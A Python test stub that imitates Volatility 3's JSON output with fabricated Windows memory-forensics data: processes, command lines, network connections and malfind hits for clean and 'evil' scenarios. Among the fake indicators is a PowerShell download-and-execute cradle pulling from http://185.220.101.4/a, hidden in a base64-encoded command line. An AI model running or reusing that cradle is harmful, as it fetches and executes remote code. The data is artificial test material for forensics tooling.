#!/usr/bin/env python3
"""Stand-in for Volatility 3's `vol` CLI. Emits JSON in the exact shape of
Volatility's JSON renderer (rows, __children, ISO datetimes, null for absent),
chosen by a 'SCENARIO:<name>' marker at the start of the image file."""

import base64
import json
import sys

T = "2026-12-10T08:{:02d}:00+00:00"


def t(minute):
    return T.format(minute)


def P(pid, ppid, name, minute, exit_minute=None, threads=5):
    return {"PID": pid, "PPID": ppid, "ImageFileName": name, "Offset(V)": 0xFFFF800000000000 + pid * 0x100,
            "Threads": threads, "Handles": 100, "SessionId": 1 if pid > 1000 else 0, "Wow64": False,
            "CreateTime": t(minute), "ExitTime": t(exit_minute) if exit_minute is not None else None,
            "File output": "Disabled", "__children": []}


PS_CMD = "IEX (New-Object Net.WebClient).DownloadString('http://185.220.101.4/a')"
PS_ENC = base64.b64encode(PS_CMD.encode("utf-16-le")).decode()

BASE = [  # (pid, ppid, name, minute, path, cmd)
    (4, 0, "System", 0, "", ""),
    (340, 4, "smss.exe", 1, "\\SystemRoot\\System32\\smss.exe", "\\SystemRoot\\System32\\smss.exe"),
    (512, 400, "wininit.exe", 2, "C:\\Windows\\System32\\wininit.exe", "wininit.exe"),
    (620, 512, "services.exe", 3, "C:\\Windows\\System32\\services.exe", "C:\\Windows\\system32\\services.exe"),
    (636, 512, "lsass.exe", 3, "C:\\Windows\\System32\\lsass.exe", "C:\\Windows\\system32\\lsass.exe"),
    (800, 620, "svchost.exe", 4, "C:\\Windows\\System32\\svchost.exe", "C:\\Windows\\system32\\svchost.exe -k DcomLaunch"),
    (900, 800, "taskhostw.exe", 6, "C:\\Windows\\System32\\taskhostw.exe", "taskhostw.exe"),
    (2000, 1900, "explorer.exe", 10, "C:\\Windows\\explorer.exe", "C:\\Windows\\Explorer.EXE"),
    (4000, 2000, "chrome.exe", 12, "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
     "\"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe\""),
]
EVIL = [
    (3000, 2000, "WINWORD.EXE", 20, "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
     "\"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE\" /n invoice.docm"),
    (3100, 3000, "powershell.exe", 21, "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
     f"powershell.exe -nop -w hidden -enc {PS_ENC}"),
    (3300, 2000, "svchost.exe", 22, "C:\\Users\\Public\\svchost.exe", "C:\\Users\\Public\\svchost.exe"),
    (3400, 2000, "scvhost.exe", 23, "C:\\Users\\Bob\\AppData\\Local\\Temp\\scvhost.exe", "scvhost.exe"),
    (3500, 2000, "lsass.exe", 24, "C:\\Windows\\Temp\\lsass.exe", "C:\\Windows\\Temp\\lsass.exe"),
    (4200, 2000, "rundll32.exe", 25, "", "rundll32.exe C:\\Users\\Public\\x.dll,Start"),
]


def scenario_rows(name):
    procs = BASE + (EVIL if name in ("evil", "oldvol", "nonetscan") else [])
    pslist = [P(p, pp, n, m) for p, pp, n, m, _, _ in procs]
    pslist.append(P(4100, 2000, "notepad.exe", 30, exit_minute=31, threads=0))
    psscan = [dict(r) for r in pslist]
    if name in ("evil", "oldvol", "nonetscan"):
        psscan.append(P(4444, 2000, "evil.exe", 26))                       # hidden: scan only, still running
        psscan.append(P(4300, 2000, "setup.exe", 15, exit_minute=16, threads=0))  # just terminated
        psscan.append(P(13, 0, "\x01\x02", 0))                               # pool garbage
    # pstree: nested by parent, with Path/Cmd columns
    info = {p: (path, cmd) for p, _, _, _, path, cmd in procs}
    nodes = {}
    for r in pslist:
        node = dict(r)
        node["Audit"], node["Cmd"], node["Path"] = "", info.get(r["PID"], ("", ""))[1], info.get(r["PID"], ("", ""))[0]
        node["__children"] = []
        nodes[r["PID"]] = node
    roots = []
    for pid, node in nodes.items():
        parent = nodes.get(node["PPID"])
        (parent["__children"] if parent else roots).append(node)
    cmdline = [{"PID": p, "Process": n, "Args": c or "Required memory at 0x0 is not valid", "__children": []}
               for p, _, n, _, _, c in procs]
    netscan = [
        {"Offset": 1, "Proto": "TCPv4", "LocalAddr": "0.0.0.0", "LocalPort": 135, "ForeignAddr": "0.0.0.0",
         "ForeignPort": 0, "State": "LISTENING", "PID": 800, "Owner": "svchost.exe", "Created": t(4), "__children": []},
        {"Offset": 2, "Proto": "TCPv4", "LocalAddr": "10.0.0.5", "LocalPort": 50100, "ForeignAddr": "142.250.74.14",
         "ForeignPort": 443, "State": "ESTABLISHED", "PID": 4000, "Owner": "chrome.exe", "Created": t(13), "__children": []},
    ]
    if name in ("evil", "oldvol"):
        netscan += [
            {"Offset": 3, "Proto": "TCPv4", "LocalAddr": "10.0.0.5", "LocalPort": 50200, "ForeignAddr": "185.220.101.4",
             "ForeignPort": 80, "State": "ESTABLISHED", "PID": 3100, "Owner": "powershell.exe", "Created": t(21), "__children": []},
            {"Offset": 4, "Proto": "TCPv4", "LocalAddr": "10.0.0.5", "LocalPort": 50300, "ForeignAddr": "45.33.32.156",
             "ForeignPort": 443, "State": "ESTABLISHED", "PID": 4200, "Owner": "rundll32.exe", "Created": t(25), "__children": []},
        ]
    malfind = []
    if name in ("evil", "oldvol", "nonetscan"):
        malfind = [
            {"PID": 2000, "Process": "explorer.exe", "Start VPN": 0x2A0000, "End VPN": 0x2C0FFF, "Tag": "VadS",
             "Protection": "PAGE_EXECUTE_READWRITE", "CommitCharge": 33, "PrivateMemory": 1, "File output": "Disabled",
             "Notes": "MZ header", "Hexdump": "4d 5a 90 00 03 00 00 00", "Disasm": "dec ebp; pop edx", "__children": []},
            {"PID": 4000, "Process": "chrome.exe", "Start VPN": 0x7FF0000, "End VPN": 0x7FFFFFF, "Tag": "VadS",
             "Protection": "PAGE_EXECUTE_READWRITE", "CommitCharge": 4, "PrivateMemory": 1, "File output": "Disabled",
             "Notes": None, "Hexdump": "48 89 5c 24 08 57", "Disasm": "mov [rsp+8], rbx", "__children": []},
            {"PID": 3300, "Process": "svchost.exe", "Start VPN": 0x500000, "End VPN": 0x501FFF, "Tag": "VadS",
             "Protection": "PAGE_EXECUTE_READWRITE", "CommitCharge": 2, "PrivateMemory": 1, "File output": "Disabled",
             "Notes": None, "Hexdump": "fc 48 83 e4 f0 e8", "Disasm": "cld; and rsp, -16", "__children": []},
        ]
    info_rows = [{"Variable": k, "Value": v, "__children": []} for k, v in (
        ("Kernel Base", 0xF80000000000), ("Is64Bit", True), ("NtMajorVersion", 10), ("NtMinorVersion", 0),
        ("NtBuildLab", "19041.1.amd64fre.vb_release.191206-1406"), ("KeNumberProcessors", 4),
        ("SystemTime", "2026-12-10T09:00:00+00:00"), ("NtProductType", "NtProductWinNt"))]
    return {"windows.info": info_rows, "windows.pslist": pslist, "windows.psscan": psscan, "windows.pstree": roots,
            "windows.cmdline": cmdline, "windows.netscan": netscan, "windows.malware.malfind": malfind,
            "windows.malfind": malfind}


def main():
    args = sys.argv[1:]
    sys.stderr.write("Volatility 3 Framework 2.28.2\n")
    image = args[args.index("-f") + 1]
    plugin = args[-1]
    with open(image, "rb") as fh:
        head = fh.read(64).decode("ascii", "ignore")
    name = head.split("SCENARIO:", 1)[1].split()[0] if "SCENARIO:" in head else "clean"
    if name == "notwindows":  # exactly how Volatility 3 2.28.2 reports it
        sys.stdout.write("\nUnsatisfied requirement plugins.Info.kernel.layer_name: \n"
                         "Unsatisfied requirement plugins.Info.kernel.symbol_table_name: \n\n"
                         "A translation layer requirement was not fulfilled.  Please verify that:\n")
        sys.stderr.write("Unable to validate the plugin requirements: "
                         "['plugins.Info.kernel.layer_name', 'plugins.Info.kernel.symbol_table_name']\n")
        sys.exit(1)
    if name == "oldvol" and plugin == "windows.malware.malfind":
        sys.stderr.write("usage: vol [-h] ...\nvol: error: argument PLUGIN: invalid choice windows.malware.malfind "
                         "(choose from banners.Banners, windows.malfind.Malfind, windows.pslist.PsList)\n")
        sys.exit(2)
    if name == "nonetscan" and plugin == "windows.netscan":
        sys.stderr.write("Unable to validate the plugin requirements: netscan pool\n")
        sys.exit(1)
    rows = scenario_rows(name)
    if plugin not in rows:
        sys.stderr.write(f"vol: error: argument PLUGIN: invalid choice {plugin} (choose from banners.Banners)\n")
        sys.exit(2)
    sys.stdout.write("\n" + json.dumps(rows[plugin], indent=2, sort_keys=True) + "\n")


main()
